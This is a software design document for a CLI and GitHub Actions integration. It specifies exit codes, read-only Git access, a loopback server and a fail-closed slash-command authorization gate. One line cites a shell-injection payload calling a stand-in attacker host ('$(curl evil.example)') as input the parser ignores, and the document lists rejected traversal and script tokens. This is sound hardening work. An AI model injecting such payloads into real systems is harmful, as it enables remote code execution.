# 05a. TRD II — Domain & Essential Complexity Design (`cli-github-action`)

> **Stage 4 (`5_Domain_TRD2`) · Owner:** `tech-lead-domain` (`cli-github-action`)  
> **Upstream Human Gates Verified:** [`04a-trd-i-c4.md`](../../04a-trd-i-c4.md) (`status: approved`, `approved_by: human`), [`04b-arch-amendment.md`](../../04b-arch-amendment.md) (`status: approved`, `approved_by: human`)  
> **Independent QA Fixtures:** [`03c-test-fixtures.md`](../../03c-test-fixtures.md) (`AC-2`, `AC-3`, `AC-11`, `AC-12`)  
> **State Diagram Flag:** `state_diagram_needed: true` (inherited from `02b-epic-prd.md`; encodes the `CliExecutionSession` and fail-closed `SlashCommandAuthorizationGate` pure reducers)  
> **Owned Workspace Surfaces:** `packages/cli/**`, `.github/workflows/contrapunctum-drift.yml`, `.github/workflows/contrapunctum-slash-commands.yml`, and governance updates from approved `04b-arch-amendment.md` (`.github/workflows/pr-track-guard.yml`, `AGENTS.md`, `CONTRIBUTING.md`)  
> **Allowed Upstream Dependencies:** `@contrapunctum/core`, `@contrapunctum/workspace`, `@contrapunctum/svg`, and inert built static assets of `@contrapunctum/viewer` (`packages/viewer/dist`)

---

## 1. First-Principles Domain Invariants

The `cli-github-action` domain is the **Node.js `>= 22` Composition Root, Deterministic CLI Oracle, Offline Local Studio Host, and Hardened GitHub Actions Trust Boundary** for `contrapunctum`. Before naming Node HTTP servers, argument parsers, or GitHub YAML syntax, the domain enforces six irreducible invariants:

1. **Deterministic Exit-Code & Stream Purity Contract (`AC-2`, `12-Factor #11`):**
   - `stdout` is strictly reserved for machine-readable output (canonical JSON for `check --json` / `impact --json`, sanitized SVG for `diff --format svg`, Markdown summary for `impact`). Human diagnostics, warnings, server startup banners, and error traces MUST write exclusively to `stderr`.
   - Exit codes form a closed 3-value domain (`CliExitCode`):
     - `0` (`OK`): Validation passed, diff/impact emitted, local server shut down cleanly, or slash command safely ignored/published.
     - `1` (`DOMAIN_FAILURE`): LikeC4 DSL syntax/model error, forward `DANGLING_SOURCE`, or reverse `UNMAPPED_FILE` drift failure.
     - `2` (`USAGE_OR_ENV_ERROR`): Unknown CLI flag, malformed ref range, unreadable/invalid `contrapunctum.config.json`, or missing/unresolvable Git ref.
2. **Deterministic Diagnostic Ordering & Latency Budgets (`AC-2`, `AC-3`):**
   - `check --json` MUST emit `schemaVersion: "1.0"` with `diagnostics[]` sorted strictly by `(file, line, code)` regardless of OS directory traversal order, completing in `< 200ms` on a 30-node / 50-file repository.
   - `diff <base>..<head>` MUST render a 1-hop PR Delta SVG in `< 300ms` on a 30-node model with zero Chromium/Playwright processes, byte-identical SHA-256 across repeated runs, and valid output for zero-delta (`base..base`) comparisons.
3. **Zero Working-Tree Mutation (`AC-12`):**
   - Any Git-ref operation (`check --ref <r>`, `diff <base>..<head>`, `impact <base>..<head>`, `view [base..head]`) MUST read repository objects strictly read-only via `RefFileSystem` (`LocalGitFS`: `git ls-tree` + `git cat-file --batch`). It MUST NEVER run `git checkout`, modify tracked files, or disturb untracked dirty files (`UNCOMMITTED.tmp`).
   - When `check` is invoked *without* `--ref`, it inspects the current working tree (excluding `ignoreGlobs`) and reports `"ref": "HEAD"` so both uncommitted local edits (`FIX-AC2-REPO`) and committed trees are caught deterministically.
4. **Loopback-Only Offline Hosting & Clean Disposability (`AC-12`, `12-Factor #7, #9`):**
   - `contrapunctum view` MUST bind strictly to `127.0.0.1` (supporting `--port 0` ephemeral binding for tests), serve static SPA assets with strict CSP headers (`04b` Amendment `A2`), reject path-traversal attempts (`..`, absolute paths, NUL bytes) on local file endpoints, and cleanly close sockets + dispose `ModelCompiler` on `SIGINT`/`SIGTERM` with exit `0`.
5. **Fail-Closed GitHub Actions Untrusted-Fork Isolation (`AC-11`, `04b` Amendment `A3`):**
   - Untrusted `pull_request` workflows MUST declare top-level `permissions: {}`, job-level `contents: read`, `persist-credentials: false`, 40-char lowercase SHA-pinned `uses:`, and zero `secrets.*`.
   - Privileged `issue_comment` slash-command workflows MUST enforce a 4-stage fail-closed gate before any side effect:
     1. `issue.pull_request != null` (ignore non-PR issues),
     2. `author_association ∈ {OWNER, MEMBER, COLLABORATOR}`,
     3. Live GitHub collaborator permission `∈ {admin, maintain, write}` (blocking read-only collaborators),
     4. Strictly allowlisted `/c4 diff` or `/c4 impact` parsed from an `env:` variable (zero `${{ github.event.comment.body }}` shell interpolation; trailing injection strings like `$(curl evil.example)` ignored as inert data).
   - Fork PR `.c4` and config files MUST be read strictly as inert blobs via `GitHubAPIFS` (using `base.sha` and `head.sha`) — NEVER checking out fork code or running `pnpm install` on fork repositories.
6. **Pure Reducer Transition Law ($\text{State}_t \times \text{Command} \rightarrow \text{State}_{t+1} \cup \text{Error}$):**
   - Both the CLI execution lifecycle (`CliExecutionSession`) and the slash-command security gate (`SlashCommandAuthorizationGate`) are modeled as pure, referentially transparent state machines under `packages/cli/src/domain/` with zero `node:*` imports.

### Pure Reducer State Machine Diagram (`SD-1..SD-3`)

![05a Pure Reducer State Machines — cli-github-action](../../diagrams/05a-cli-github-action-state.excalidraw.svg)

> **Editable Source:** [`../../diagrams/05a-cli-github-action-state.excalidraw`](../../diagrams/05a-cli-github-action-state.excalidraw)  
> **Rendered Preview:** [`../../diagrams/05a-cli-github-action-state.excalidraw.svg`](../../diagrams/05a-cli-github-action-state.excalidraw.svg)

---

## 2. Essential Complexity (Pure Domain Core — `packages/cli/src/domain/`)

All files under `packages/cli/src/domain/**` MUST contain **zero** imports of `node:*`, `process`, `fetch`, filesystem, HTTP, or child-process APIs. They import only TypeScript primitives and pure types/functions from `@contrapunctum/core`.

### 2.1 Domain Directory Layout (`packages/cli/src/domain/`)

| Module | Role | Key Pure Behavior & Invariants |
|---|---|---|
| `exit-code.ts` | Value Object (`CliExitCode`) | Closed 3-code domain (`0`, `1`, `2`), semantic factories (`ok()`, `domainFailure()`, `usageError()`), predicates (`isSuccess()`, `toNumeric()`). |
| `ref-spec.ts` | Value Object (`RefSpec`) | Parses single ref or `base..head` / `base...head`; rejects control chars, NUL bytes, leading `-` flag injection, and whitespace; exposes `isRange()`, `baseRef()`, `headRef()`, `canonicalLabel()`. |
| `bind-address.ts` | Value Object (`BindAddress`) | Enforces loopback-only `127.0.0.1` invariant and integer port `0..65535`; rejects `0.0.0.0` or arbitrary hostnames; formats `http://127.0.0.1:<port>`. |
| `config.ts` | Value Object (`ContrapunctumConfig`) & Factory | Validates optional `contrapunctum.config.json` (`coveredGlobs`, `ignoreGlobs`, `architectureRoots`, `theme`, `tours`); applies zero-config defaults (`architecture/**/*.c4` fallback `**/*.c4`); rejects malformed schema with `CliUsageError` (exit `2`). |
| `check-report.ts` | Value Object (`CheckJsonReport`) | Wraps `@contrapunctum/core` `DriftReport` + `CompileDiagnostic[]`; guarantees deterministic sort by `(file, line, code)`, counts accuracy (`errors`, `warnings`), `schemaVersion: "1.0"`, and pure JSON serialization (`toStdoutJson()`). |
| `cli-session.ts` | Aggregate Root (`CliExecutionSession`) | Pure reducer `IDLE -> PARSED -> CONFIG_LOADED -> EXECUTING -> COMPLETED(0) | FAILED_DOMAIN_GATE(1) | FAILED_USAGE_OR_ENV(2) | SERVING_LOCAL -> SHUTTING_DOWN -> COMPLETED(0)`. Rejects illegal state jumps. |
| `slash-command.ts` | Value Objects (`SlashCommandInvocation`, `SlashCommandCommentCard`) | Total-function parser matching only leading `/c4 diff` or `/c4 impact` (with optional `--theme light|dark`), ignoring arbitrary trailing payload (`$(...)`, backticks); renders sanitized PR comment card with 1-hop blast-radius table and Studio deep link. |
| `slash-gate.ts` | Aggregate Root (`SlashCommandAuthorizationGate`) & Specifications | Composable `Specification<T>` rules (`IsPullRequestSpec`, `AllowedAuthorAssociationSpec`, `WriteOrHigherPermissionSpec`, `SupportedSlashCommandSpec`) driving fail-closed transitions `RECEIVED -> PR_VERIFIED -> ASSOC_VERIFIED -> PERM_VERIFIED -> AUTHORIZED -> POSTED_PR_CARD` or `IGNORED_NOOP` / `REJECTED_UNAUTHORIZED`. |
| `workflow-audit.ts` | Pure Security Specifications (`WorkflowSecurityAuditor`) | Reusable pure `Specification<WorkflowDocument>` checks verifying `AC-11` invariants (`permissions: {}`, `contents: read`, `persist-credentials: false`, 40-char SHA-pinned `uses:`, zero `secrets.*` on `pull_request`, zero `${{ github.event.comment.body }}` in `run:`, zero fork `pnpm install`). |
| `ports.ts` | Consumer-Owned ISP Ports (`<= 4` methods each) | Declares `CliOutputWriter`, `ConfigFileReader`, `ArtifactFileWriter`, `LocalSpaServer`, and `SlashActionGitHubPort`. |
| `handlers.ts` | Command Strategy Handlers (`CliCommandHandler`) | Pure application orchestrators (`CheckCommandHandler`, `DiffCommandHandler`, `ImpactCommandHandler`, `ViewCommandHandler`, `SlashActionHandler`) delegating all I/O through ISP ports. |

### 2.2 Pure State Transition Tables

#### A. `CliExecutionSession` Transitions

| Current State | Command / Event | Guard / Invariant | Next State | Exit Code |
|---|---|---|---|---|
| `IDLE` | `parseArgv(argv)` | Valid subcommand (`check`\|`diff`\|`impact`\|`view`\|`action`), known flags, valid `RefSpec` & `BindAddress` | `PARSED` | — |
| `IDLE` | `parseArgv(argv)` | Unknown flag (`--invalid-flag`), missing required arg, invalid port, or unsafe ref token | `FAILED_USAGE_OR_ENV` | `2` |
| `PARSED` | `attachConfig(raw)` | Optional config absent (zero-config default) OR valid JSON schema | `CONFIG_LOADED` | — |
| `PARSED` | `attachConfig(raw)` | Invalid JSON or wrong field types in `contrapunctum.config.json` | `FAILED_USAGE_OR_ENV` | `2` |
| `CONFIG_LOADED` | `beginExecution()` | Always valid from `CONFIG_LOADED` | `EXECUTING` | — |
| `EXECUTING` | `completeWithOutput(stdout, ok)` | `check` `ok === true`, or `diff`/`impact`/`action` succeeded | `COMPLETED` | `0` |
| `EXECUTING` | `failDomain(stdout, stderr)` | `check` found `DANGLING_SOURCE`, `UNMAPPED_FILE`, or DSL error | `FAILED_DOMAIN_GATE` | `1` |
| `EXECUTING` | `failUsageOrEnv(stderr)` | Missing/unresolvable Git ref (`--ref does-not-exist`) or unreadable target path | `FAILED_USAGE_OR_ENV` | `2` |
| `EXECUTING` | `enterLocalServerMode(url)` | Subcommand is `view` and `127.0.0.1` listener bound | `SERVING_LOCAL` | — |
| `SERVING_LOCAL` | `requestShutdown(sig)` | `sig ∈ {'SIGINT', 'SIGTERM'}` | `SHUTTING_DOWN` | — |
| `SHUTTING_DOWN` | `completeShutdown()` | Listener closed and `ModelCompiler.dispose()` settled | `COMPLETED` | `0` |

#### B. `SlashCommandAuthorizationGate` Transitions (Fail-Closed)

| Current State | Guard Checked | On Pass | On Fail (0 PR Comments Posted) |
|---|---|---|---|
| `RECEIVED` | `IsPullRequestSpec`: `event.isPullRequest === true` | `PR_VERIFIED` | `IGNORED_NOOP` (`exit 0`) |
| `PR_VERIFIED` | `AllowedAuthorAssociationSpec`: `assoc ∈ {OWNER, MEMBER, COLLABORATOR}` | `ASSOC_VERIFIED` | `REJECTED_UNAUTHORIZED` (`exit 0`) |
| `ASSOC_VERIFIED` | `WriteOrHigherPermissionSpec`: `livePerm ∈ {admin, maintain, write}` | `PERM_VERIFIED` | `REJECTED_UNAUTHORIZED` (`exit 0`) |
| `PERM_VERIFIED` | `SupportedSlashCommandSpec`: `SlashCommandInvocation.parse(envBody) !== null` | `AUTHORIZED` | `IGNORED_NOOP` (`exit 0`) |
| `AUTHORIZED` | Inert `GitHubAPIFS` read + SVG/Markdown sanitize + `postIssueComment` | `POSTED_PR_CARD` (`exit 0`) | `FAILED_SAFE` (`stderr` log, no secret leak) |

---

## 3. Accidental Complexity (Adapters / Infrastructure)

All runtime side effects live strictly in `packages/cli/src/adapters/**`, `packages/cli/src/bin.ts`, and `.github/workflows/*.yml`:

1. **Node Stream & File Adapters (`packages/cli/src/adapters/node-io.ts`):**
   - `NodeProcessOutputWriter` (`CliOutputWriter`): writes `stdout` via `process.stdout.write` and diagnostics via `process.stderr.write`.
   - `NodeConfigFileReader` (`ConfigFileReader`): reads optional `contrapunctum.config.json` via `node:fs/promises`.
   - `NodeArtifactFileWriter` (`ArtifactFileWriter`): atomically writes `--layout-bundle <path>` via `node:fs/promises` (creating parent dirs if needed).
2. **Working-Tree Snapshot Adapter (`packages/cli/src/adapters/worktree-fs.ts`):**
   - Implements `@contrapunctum/core`'s `RefFileSystem` strictly for default no-`--ref` `contrapunctum check` invocations: scans the workspace directory (skipping `.git`, `node_modules`) in deterministic lexical order so uncommitted deletions (`DANGLING_SOURCE`) and uncommitted additions (`UNMAPPED_FILE`) in `FIX-AC2-REPO` are detected in `<200ms`.
   - Whenever `--ref <ref>` is specified (or for `diff`, `impact`, `view`), the Composition Root injects `LocalGitFS` from `@contrapunctum/workspace` (strictly read-only `git ls-tree` + `git cat-file --batch`, zero checkout).
3. **Offline Loopback SPA Server (`packages/cli/src/adapters/local-http-server.ts`):**
   - Implements `LocalSpaServer` using `node:http` bound strictly to `BindAddress` (`127.0.0.1`, port `0` supported).
   - Serves pre-built static assets from `packages/viewer/dist` (with fallback minimal offline shell HTML when viewer bundle is absent during isolated CLI tests), attaching the mandatory `04b` Amendment `A2` CSP header on every HTML response.
   - Exposes read-only JSON routes (`/api/local/meta`, `/api/local/bundle`, `/api/local/file?ref=&path=`) backed exclusively by `LocalGitFS` with strict path normalization & traversal rejection (`400` on `..` or absolute paths).
   - Traps `SIGINT` and `SIGTERM`, calls `server.closeAllConnections()` + `server.close()`, and disposes `ModelCompiler` cleanly.
4. **GitHub Action Slash-Command Adapter (`packages/cli/src/adapters/github-action-client.ts`):**
   - Implements `SlashActionGitHubPort` using Node 22 native `fetch` against `https://api.github.com` with `Authorization: Bearer ${GITHUB_TOKEN}` (never logged to `stdout`/`stderr`):
     - `GET /repos/{owner}/{repo}/collaborators/{username}/permission` -> maps `permission` (`admin` | `maintain` | `write` | `read` | `none`).
     - `GET /repos/{owner}/{repo}/pulls/{pr}` -> extracts `{ baseSha, headSha, baseRef, headRef }`.
     - `POST /repos/{owner}/{repo}/issues/{pr}/comments` -> posts the sanitized `SlashCommandCommentCard` Markdown.
   - Wires `GitHubAPIFS` from `@contrapunctum/workspace` to fetch fork `.c4` and config blobs as inert data by `baseSha` and `headSha` (zero checkout execution, zero `pnpm install`).
5. **Hardened GitHub Actions Workflows (`.github/workflows/`):**
   - `.github/workflows/contrapunctum-drift.yml`: `pull_request` workflow (`permissions: {}`, job `contents: read`, `persist-credentials: false`, 40-char SHA-pinned actions, zero `secrets.*`).
   - `.github/workflows/contrapunctum-slash-commands.yml`: `issue_comment` workflow (`permissions: {}`, PR-only guard, `author_association` pre-filter, `env:` variable passing for `github.event.comment.body`, zero `${{ github.event.comment.body }}` in `run:`, trusted base-repo/pinned release execution, zero fork checkout or `pnpm install`).
   - `.github/workflows/pr-track-guard.yml`: updated per approved `04b` Amendment `A1` to guard `(^|/)packages/core/src/|(^|/)internal/domain/|(^|/)ports\.(go|ts)$`.

---

## 4. SOLID Interface Contracts & API Schemas

### 4.1 Consumer-Owned ISP Ports (`packages/cli/src/domain/ports.ts` — Max 4 Methods Each)

Every port is owned by `packages/cli/src/domain/` and strictly obeys `<= 4` methods (ISP & DIP):

```ts
// packages/cli/src/domain/ports.ts — Zero node:* imports; <= 4 methods per interface

import type { BindAddress } from './bind-address.js';

export interface CliOutputWriter {
  writeStdout(chunk: string): void;
  writeStderr(chunk: string): void;
}

export interface ConfigFileReader {
  exists(path: string): Promise<boolean>;
  readText(path: string): Promise<string>;
}

export interface ArtifactFileWriter {
  writeFile(path: string, content: string): Promise<void>;
}

export interface LocalSpaRequest {
  readonly method: string;
  readonly pathname: string;
  readonly searchParams: Readonly<Record<string, string>>;
}

export interface LocalSpaResponse {
  readonly status: number;
  readonly headers: Readonly<Record<string, string>>;
  readonly body: string | Uint8Array;
}

export type LocalSpaRequestHandler = (req: LocalSpaRequest) => Promise<LocalSpaResponse>;

export interface BoundServerHandle {
  readonly url: string;
  readonly port: number;
}

export interface LocalSpaServer {
  start(bind: BindAddress, handler: LocalSpaRequestHandler): Promise<BoundServerHandle>;
  stop(): Promise<void>;
  openBrowser(url: string): Promise<void>;
}

export type RepoPermissionLevel = 'admin' | 'maintain' | 'write' | 'read' | 'none';

export interface PullRequestRefs {
  readonly baseRef: string;
  readonly headRef: string;
  readonly baseSha: string;
  readonly headSha: string;
}

export interface PublishedCommentReceipt {
  readonly id: number;
  readonly htmlUrl: string;
}

export interface SlashActionGitHubPort {
  getCollaboratorPermission(
    owner: string,
    repo: string,
    username: string,
  ): Promise<RepoPermissionLevel>;
  getPullRequestMeta(owner: string, repo: string, prNumber: number): Promise<PullRequestRefs>;
  postIssueComment(
    owner: string,
    repo: string,
    prNumber: number,
    markdownBody: string,
  ): Promise<PublishedCommentReceipt>;
}
```

In addition, `packages/cli` consumes the 3 cross-domain ports defined in `packages/core/src/ports.ts` (`RefFileSystem` [3 methods], `ModelCompiler` [2 methods], `GraphvizLayoutEngine` [2 methods]).

### 4.2 CLI Command & Schema Contracts

#### A. `contrapunctum check --json` Output Schema (`stdout`, `AC-2`)

```json
{
  "schemaVersion": "1.0",
  "ok": true,
  "ref": "HEAD",
  "counts": {
    "errors": 0,
    "warnings": 0
  },
  "diagnostics": [
    {
      "code": "DANGLING_SOURCE",
      "severity": "error",
      "file": "architecture/model.c4",
      "line": 11,
      "message": "C3 component c1.sys.c2.api.c3.billing references missing source path 'src/billing/index.ts'",
      "fqn": "c1.sys.c2.api.c3.billing"
    }
  ]
}
```
- **Invariant:** `diagnostics` MUST be sorted lexicographically by `(file ASC, line ASC, code ASC)` (with missing `line` normalized to `0`).
- **Codes:** `DANGLING_SOURCE` (forward C3 anchor missing), `UNMAPPED_FILE` (reverse `coveredGlobs` file unmapped), `DSL_SYNTAX_ERROR` / `DSL_MODEL_ERROR` (LikeC4 parser/compiler error).

#### B. `contrapunctum diff <base>..<head>` CLI Contract (`AC-3`)

- Flags:
  - `--format <svg|json>` (default: `svg`)
  - `--theme <light|dark>` (default: `light`)
  - `--layout-bundle <path>` (optional; writes `LayoutBundleV1` JSON containing `schemaVersion: "1.0"`, `baseSha`, `headSha`, `diff`, `blastRadius`, and `json0` coordinates)
  - `--config <path>` (optional; defaults to `./contrapunctum.config.json`)
- Output: Sanitized, Okabe-Ito WCAG AA (`>= 4.5:1`), byte-identical SVG written to `stdout`.

#### C. `contrapunctum impact <ref-or-range>` CLI Contract (`US-6`)

- Flags: `--json`, `--config <path>`.
- Output: Canonical 1-hop blast-radius summary (`changedElements[]`, `changedRelations[]`, `neighbors1Hop[]`, `affectedSourceFiles[]`) sorted by FQN.

#### D. `contrapunctum view [base..head]` Offline Local Server Contract (`AC-12`)

- Flags: `--port <0..65535>` (default `4173`; `--port 0` binds an ephemeral OS port), `--no-open`, `--config <path>`.
- `stderr` emits structured readiness line (`{"event":"server_listening","url":"http://127.0.0.1:<port>","mode":"offline-local-git"}`) so automated tests and users can discover ephemeral ports without polluting `stdout`.
- Local read-only API endpoints:
  - `GET /api/local/meta`: `{ mode: "offline-local-git", baseRef, headRef, baseSha, headSha, config }`
  - `GET /api/local/bundle`: pre-computed `{ diff, blastRadius, layoutBundle, patches }`
  - `GET /api/local/file?ref=<sha>&path=<relpath>`: raw UTF-8 file text via `LocalGitFS` (`400` on path traversal, `404` on missing object).

#### E. `contrapunctum.config.json` Schema (`US-1`, `AC-2`, `AC-6`)

```json
{
  "architectureRoots": ["architecture"],
  "coveredGlobs": ["src/**/*.ts"],
  "ignoreGlobs": ["**/*.test.ts", "src/generated/**"],
  "theme": "auto",
  "tours": [
    { "view": "c1_context", "notes": "System overview" }
  ]
}
```

#### F. GitHub Slash-Command Comment Card Contract (`AC-11`, `US-6`)

- Strictly sanitized Markdown card posted via `SlashActionGitHubPort.postIssueComment`:
  - Header badge: `## Contrapunctum C1–C3 PR Delta` (or `Blast Radius Impact`)
  - Sanitized SVG summary (data-URI or collapsible `<details>` block with zero `<script>`, `<foreignObject>`, `on*`, or `javascript:`)
  - Canonical FQN-sorted 1-hop blast-radius Markdown table (`Status`, `Element FQN`, `Kind`, `Source`)
  - Studio deep link: `[Open Interactive C1–C3 Studio](<STUDIO_BASE_URL>/gh/<owner>/<repo>/pull/<pr>)`

---

## 5. 12-Factor App / Agent Compliance

| Factor / Agent Principle | Concrete Enforcement in `cli-github-action` |
|---|---|
| **II. Dependencies** | `packages/cli/package.json` explicitly declares `@contrapunctum/core`, `@contrapunctum/workspace`, `@contrapunctum/svg`; zero Playwright/Chromium or global `dot` binaries. |
| **III. Config** | Zero hardcoded credentials or repo URLs. Reads CLI flags, optional `contrapunctum.config.json`, and `GITHUB_TOKEN` / `STUDIO_BASE_URL` / `COMMENT_BODY` strictly from environment variables. |
| **IV. Backing Services** | `.git` object store (`LocalGitFS`), GitHub REST API (`GitHubAPIFS`, `SlashActionGitHubPort`), and HTTP server (`LocalSpaServer`) are swappable adapters behind domain-owned ports. |
| **VI. Stateless Processes** | `check`, `diff`, `impact`, and `action slash-command` are 100% stateless single-shot invocations with zero persistent daemon or database. |
| **VII. Port Binding** | `contrapunctum view` binds exclusively to loopback `127.0.0.1` via `BindAddress` VO (`--port 0` supported for parallel hermetic tests). |
| **IX. Disposability** | Sub-200ms `check` and sub-300ms WASM `diff` cold execution; `view` traps `SIGINT`/`SIGTERM`, closes active keep-alive sockets (`closeAllConnections`), and disposes `ModelCompiler` cleanly. |
| **XI. Logs & Stream Purity** | Machine-readable JSON/SVG/Markdown writes exclusively to `stdout`; structured warnings/errors/startup events write exclusively to `stderr`. `GITHUB_TOKEN` is redacted and never logged. |
| **Deterministic Agent Oracle** | `contrapunctum check --json` serves as a sub-200ms deterministic verification oracle (`schemaVersion`, `ok`, sorted `diagnostics[]`, exit `0`/`1`/`2`) with zero CI LLM calls. |
| **Untrusted-Input & Fork Hygiene** | `issue_comment` events pass untrusted bodies strictly via `env:`, enforce 4-stage fail-closed authorization, and read fork `.c4` files strictly as inert blobs with zero fork code execution. |

---

## 6. Domain Design Patterns & Behavioral Richness

Every core domain type in `packages/cli/src/domain/` carries behavior and enforces invariants (zero anemic `0`-method structs):

- **Aggregate Root (`CliExecutionSession`, `SlashCommandAuthorizationGate`):**
  - `CliExecutionSession` owns the entire CLI lifecycle state machine (`parseArgv`, `attachConfig`, `beginExecution`, `completeWithOutput`, `enterLocalServerMode`, `requestShutdown`, `fail`) so `bin.ts` and adapters can never mutate `exitCode` or write out-of-order streams directly.
  - `SlashCommandAuthorizationGate` owns the fail-closed 4-stage authorization state machine (`receive`, `evaluate`, `authorize`, `isAuthorized`, `shouldPostComment`), guaranteeing unauthorized commenters (`EVT-NON-PR`, `EVT-UNAUTH-ASSOC`, `EVT-READ-ONLY`) can never reach `postIssueComment`.
- **Value Object (`CliExitCode`, `RefSpec`, `BindAddress`, `ContrapunctumConfig`, `CheckJsonReport`, `SlashCommandInvocation`, `SlashCommandCommentCard`):**
  - Each Value Object validates all invariants at construction via static factories (`parse`, `fromRaw`, `create`), exposes domain behavior (`canonicalize()`, `toStdoutJson()`, `toExitCode()`, `isRange()`, `renderMarkdown()`, `assertNoUnsanitizedHtml()`), and is deeply readonly/immutable.
- **Specification Pattern (`Specification<T>`):**
  - Composable boolean predicates with `.and()` / `.not()` combinators used in two critical places:
    1. Runtime slash-command authorization (`IsPullRequestSpec`, `AllowedAuthorAssociationSpec`, `WriteOrHigherPermissionSpec`, `SupportedSlashCommandSpec`).
    2. Static GitHub Actions workflow security auditing (`HasEmptyTopLevelPermissionsSpec`, `AllActionsShaPinnedSpec`, `NoSecretsOnPullRequestSpec`, `NoRawCommentInterpolationSpec`, `NoForkInstallSpec`), directly backing `tests/cli/github-actions-security.test.ts` (`AC-11`).
- **Strategy / Command Handler Pattern (`CliCommandHandler`):**
  - Separates each CLI subcommand (`CheckCommandHandler`, `DiffCommandHandler`, `ImpactCommandHandler`, `ViewCommandHandler`, `SlashActionHandler`) into an isolated, port-injected strategy invoked by a thin `CliApplication` coordinator (`<= 4` methods).
- **Factory Pattern (`ContrapunctumConfigFactory`, `CliCompositionRootFactory`):**
  - `ContrapunctumConfigFactory` resolves zero-config defaults vs. validated `contrapunctum.config.json` overrides.
  - `CliCompositionRootFactory` wires concrete Node/Workspace/SVG adapters (`LocalGitFS`, `WorktreeSnapshotFS`, `GitHubAPIFS`, `LikeC4ModelCompiler`, `WasmGraphvizLayoutEngine`, `NodeLocalSpaServer`) at the outermost `bin.ts` boundary.
- **Repository / Adapter Port Pattern (`packages/cli/src/domain/ports.ts`):**
  - Isolates all Node.js I/O, HTTP serving, file writing, and GitHub API calls behind 5 small consumer-owned ISP interfaces (`<= 3` methods each), allowing 100% pure, sub-10ms unit testing of all reducers, parsers, and handlers without touching the filesystem or network.
